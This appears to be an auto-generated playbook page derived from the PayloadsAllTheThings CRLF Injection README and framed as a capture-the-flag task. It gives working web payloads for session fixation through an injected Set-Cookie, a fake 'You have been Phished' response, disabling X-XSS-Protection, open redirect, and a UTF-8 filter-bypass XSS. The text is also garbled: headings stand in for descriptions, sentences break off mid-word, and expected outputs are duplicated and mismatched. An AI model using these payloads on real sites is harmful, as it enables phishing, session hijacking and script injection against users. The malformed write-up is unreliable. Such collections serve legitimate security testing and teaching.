# Carriage Return Line Feed

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C352EE6B810E0010`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: CRLF Injection/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CRLF%20Injection/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Methodology Session Fixation Cross Site Scripting Open Redirect Filter Bypass Labs References

## Concept

Methodology Session Fixation Cross Site Scripting Open Redirect Filter Bypass Labs References

## Objective

Reproduce the documented solution for Carriage Return Line Feed and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Session Fixation
- Cross Site Scripting
- Cross Site Scripting (command 2)
- Open Redirect

## Phases

### analysis: Session Fixation

A typical HTTP response header looks like this: If user input value\r\nSet-Cookie: admin=true is embedded into the headers without sanitization: Now the attacker has set their own cookie.

**Expected:** HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: sessionid=abc123
...
HTTP/1.1 200 OK
Content-Type: text/html
Set-Cookie: sessionid=value
Set-Cookie: admin=true

### analysis: Cross Site Scripting

Beside the session fixation that requires a very insecure way of handling user session, the easiest way to exploit a CRLF injection is to write a new body for the page. It can be used to create a phishing page or to trigger an arbitrary Javascript code (XSS). Requested page: HTTP response: In the case of an XSS, the CRLF injection allows to inject the X-XSS-Protection header with the value value "0", to disable it. And then we can add our HTML tag containing Javascript code . Requested page: HTT

Documented artifact:
http://www.example.net/index.php?lang=en%0D%0AContent-Length%3A%200%0A%20%0AHTTP/1.1%20200%20OK%0AContent-Type%3A%20text/html%0ALast-Modified%3A%20Mon%2C%2027%20Oct%202060%2014%3A50%3A18%20GMT%0AContent-Length%3A%2034%0A%20%0A%3Chtml%3EYou%20have%20been%20Phished%3C/html%3E

**Expected:** Set-Cookie:en
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html
Last-Modified: Mon, 27 Oct 2060 14:50:18 GMT
Content-Length: 34

You have been Phished
...
HTTP/1.1 200 OK
Date: Tue, 20 Dec 2016 14:34:03 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 22907
Connection: close
X-Frame-Options: SAMEORIGIN
Last-Modified: Tue, 20 Dec 2016 11:50:50 GMT
ETag: "842fe-597b-54415a5c97a80"
Vary: Accept-Encoding
X-UA-Compatible: IE=edge
Server: NetDNA-cache/2.2
Link: https://example.com/[INJECTION STARTS HERE]
Content-Length:35
X-XSS-Protection:0

23

0

### analysis: Cross Site Scripting (command 2)

Beside the session fixation that requires a very insecure way of handling user session, the easiest way to exploit a CRLF injection is to write a new body for the page. It can be used to create a phishing page or to trigger an arbitrary Javascript code (XSS). Requested page: HTTP response: In the case of an XSS, the CRLF injection allows to inject the X-XSS-Protection header with the value value "0", to disable it. And then we can add our HTML tag containing Javascript code . Requested page: HTT

```bash
http://example.com/%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a%0d%0a0%0d%0a/%2f%2e%2e
```

**Expected:** Set-Cookie:en
Content-Length: 0

HTTP/1.1 200 OK
Content-Type: text/html
Last-Modified: Mon, 27 Oct 2060 14:50:18 GMT
Content-Length: 34

You have been Phished
...
HTTP/1.1 200 OK
Date: Tue, 20 Dec 2016 14:34:03 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 22907
Connection: close
X-Frame-Options: SAMEORIGIN
Last-Modified: Tue, 20 Dec 2016 11:50:50 GMT
ETag: "842fe-597b-54415a5c97a80"
Vary: Accept-Encoding
X-UA-Compatible: IE=edge
Server: NetDNA-cache/2.2
Link: https://example.com/[INJECTION STARTS HERE]
Content-Length:35
X-XSS-Protection:0

23

0

### analysis: Open Redirect

Inject a Location header to force a redirect for the user.

```bash
%0d%0aLocation:%20http://myweb.com
```

### exploitation: Filter Bypass

RFC 7230 states that most HTTP header field values use only a subset of the US-ASCII charset. Newly defined header fields SHOULD limit their field values to US-ASCII octets. Firefox followed the spec by stripping off any out-of-range characters when setting cookies instead of encoding them. The UTF-8 character 嘊 contains 0a in the last part of its hex format, which would be converted as \n by Firefox. An example payload using UTF-8 characters would be: URL encoded version

```js
嘊嘍content-type:text/html嘊嘍location:嘊嘍嘊嘍嘼svg/onload=alert(document.domain()嘾
```

### exploitation: Filter Bypass (command 2)

RFC 7230 states that most HTTP header field values use only a subset of the US-ASCII charset. Newly defined header fields SHOULD limit their field values to US-ASCII octets. Firefox followed the spec by stripping off any out-of-range characters when setting cookies instead of encoding them. The UTF-8 character 嘊 contains 0a in the last part of its hex format, which would be converted as \n by Firefox. An example payload using UTF-8 characters would be: URL encoded version

```js
%E5%98%8A%E5%98%8Dcontent-type:text/html%E5%98%8A%E5%98%8Dlocation:%E5%98%8A%E5%98%8D%E5%98%8A%E5%98%8D%E5%98%BCsvg/onload=alert%28document.domain%28%29%E5%98%BE
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `CRLF Injection/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/CRLF%20Injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
